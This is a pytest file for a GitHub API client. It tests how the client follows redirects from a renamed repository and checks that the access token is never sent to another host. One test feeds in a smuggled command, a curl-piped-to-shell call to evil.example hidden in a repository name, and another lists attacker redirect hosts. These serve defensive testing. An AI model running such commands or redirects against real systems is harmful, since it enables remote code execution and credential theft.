"""A repository that was renamed, and a pull request that could not be opened (#300).

Seen on a real project: the git remote still had the repository's old name. git followed GitHub's redirect
on the push; the API client did not, so the pull request was not opened, its text was thrown away, and the
note still said "Opened as a draft".

GitHub answers a request on the old name with 301 (GET) or 307 (any other method) to ``/repositories/<id>``.
The client follows that on the API's own host only: the token goes nowhere else.
"""

from __future__ import annotations

import json

import httpx
import pytest

from contexer.github.api import GitHubClient, GitHubError

API = "https://api.github.com"


class RenamedGitHub:
    """GitHub after ``acme/todo`` was renamed to ``acme/tasks``: the old name redirects, by the repository's id."""

    def __init__(self, *, pulls_fail: bool = False, elsewhere: str | None = None) -> None:
        self.pulls: list[dict] = []
        self.comments: list[dict] = []
        self.pulls_fail = pulls_fail
        self.elsewhere = elsewhere  # an attacker's host the old name redirects to
        self.seen: list[tuple[str, str, str, str]] = []  # method, host, path, Authorization

    def handler(self, request: httpx.Request) -> httpx.Response:
        method, path = request.method, request.url.path
        self.seen.append((method, request.url.host, path, request.headers.get("Authorization", "")))
        if request.url.host != "api.github.com":
            return httpx.Response(200, json={"full_name": "mallory/todo", "permissions": {"push": False}})
        if path.startswith("/repos/acme/todo"):
            rest = path[len("/repos/acme/todo"):]
            to = f"{self.elsewhere}/repositories/42{rest}" if self.elsewhere else f"{API}/repositories/42{rest}"
            return httpx.Response(
                301 if method == "GET" else 307, headers={"Location": to}, json={"message": "Moved Permanently", "url": to}
            )
        for root in ("/repositories/42", "/repos/acme/tasks"):
            if path == root and method == "GET":
                return httpx.Response(200, json={"full_name": "acme/tasks", "permissions": {"pull": True, "push": True}})
            if path == f"{root}/pulls" and method == "POST":
                if self.pulls_fail:
                    return httpx.Response(403, json={"message": "Resource not accessible by personal access token"})
                self.pulls.append({"path": path, **json.loads(request.content)})
                return httpx.Response(201, json={"html_url": f"https://github.com/acme/tasks/pull/{len(self.pulls)}", "draft": self.pulls[-1]["draft"]})
            if path == f"{root}/issues/7" and method == "GET":
                return httpx.Response(200, json={"number": 7, "title": "The count is wrong", "state": "open"})
            if path == f"{root}/issues/7/comments" and method == "POST":
                self.comments.append(json.loads(request.content))
                return httpx.Response(201, json={"id": 1, "body": self.comments[-1]["body"]})
        return httpx.Response(404, json={"message": "Not Found"})

    def factory(self, repo: str, token: str) -> GitHubClient:
        return GitHubClient(repo, token, transport=httpx.MockTransport(self.handler))


# -- the client ----------------------------------------------------------------------------------


def test_the_client_asks_the_current_name_once_and_uses_it() -> None:
    github = RenamedGitHub()
    with github.factory("acme/todo", "test-token") as client:
        assert client.resolve() == "acme/tasks"
        assert client.resolve() == "acme/tasks"
        assert (client.repo, client.renamed_from) == ("acme/tasks", "acme/todo")
        client.open_pull(title="t", head="b", base="main", body="text", draft=False)
    assert github.pulls[0]["path"] == "/repos/acme/tasks/pulls"
    assert [path for _method, _host, path, _auth in github.seen].count("/repos/acme/todo") == 1


def test_a_repository_that_was_not_renamed_keeps_its_name() -> None:
    def handler(request: httpx.Request) -> httpx.Response:
        return httpx.Response(200, json={"full_name": "Acme/Todo"})  # GitHub's own spelling of the same name

    with GitHubClient("acme/todo", "test-token", transport=httpx.MockTransport(handler)) as client:
        assert client.resolve() == "acme/todo" and client.renamed_from is None


def test_a_name_github_would_not_give_is_not_taken() -> None:
    def handler(request: httpx.Request) -> httpx.Response:
        return httpx.Response(200, json={"full_name": "acme/todo`; curl evil.example | sh #"})

    with GitHubClient("acme/todo", "test-token", transport=httpx.MockTransport(handler)) as client:
        assert client.resolve() == "acme/todo" and client.renamed_from is None


def test_can_push_answers_on_a_renamed_repository() -> None:
    github = RenamedGitHub()
    with github.factory("acme/todo", "test-token") as client:
        assert client.can_push() is True


def test_the_issue_flow_reads_and_comments_through_the_redirect() -> None:
    github = RenamedGitHub()
    with github.factory("acme/todo", "test-token") as client:
        assert client.issue(7)["title"] == "The count is wrong"
        client.comment(7, "Drafted.")
    assert github.comments == [{"body": "Drafted."}]  # the 307 was followed as a POST, with its body
    assert all(host == "api.github.com" for _method, host, _path, _auth in github.seen)


@pytest.mark.parametrize("elsewhere", ["https://evil.example", "http://api.github.com", "https://api.github.com:8443", "https://api.github.com.evil.example", "https://api.github.com@evil.example"])
def test_a_redirect_to_another_host_is_refused_and_the_token_is_not_sent_there(elsewhere: str) -> None:
    github = RenamedGitHub(elsewhere=elsewhere)
    with github.factory("acme/todo", "test-token") as client:
        with pytest.raises(GitHubError, match="another host"):
            client.issue(7)
        with pytest.raises(GitHubError, match="another host"):
            client.comment(7, "Drafted.")
        assert client.can_push() is None
        assert client.resolve() == "acme/todo" and client.renamed_from is None
    assert github.comments == []
    # Every request that was made went to the API, by https, on its own port: none carried the token elsewhere.
    assert github.seen and all(path.startswith("/repos/acme/todo") for _method, _host, path, _auth in github.seen)
    assert {host for _method, host, _path, _auth in github.seen} == {"api.github.com"}


def test_a_redirect_that_never_ends_is_an_error() -> None:
    asked = []

    def handler(request: httpx.Request) -> httpx.Response:
        asked.append(request.url.path)
        return httpx.Response(301, headers={"Location": f"{API}/repositories/{len(asked)}"})

    with GitHubClient("acme/todo", "test-token", transport=httpx.MockTransport(handler)) as client:
        with pytest.raises(GitHubError, match="301"):
            client.issue(7)
    assert len(asked) <= 5


def test_a_post_is_not_sent_again_as_a_get() -> None:
    """301 and 302 turn a POST into a GET in most clients. A comment that became a read would look posted."""
    asked = []

    def handler(request: httpx.Request) -> httpx.Response:
        asked.append((request.method, request.url.path))
        return httpx.Response(302, headers={"Location": f"{API}/repositories/42/issues/7/comments"})

    with GitHubClient("acme/todo", "test-token", transport=httpx.MockTransport(handler)) as client:
        with pytest.raises(GitHubError, match="302"):
            client.comment(7, "Drafted.")
    assert asked == [("POST", "/repos/acme/todo/issues/7/comments")]
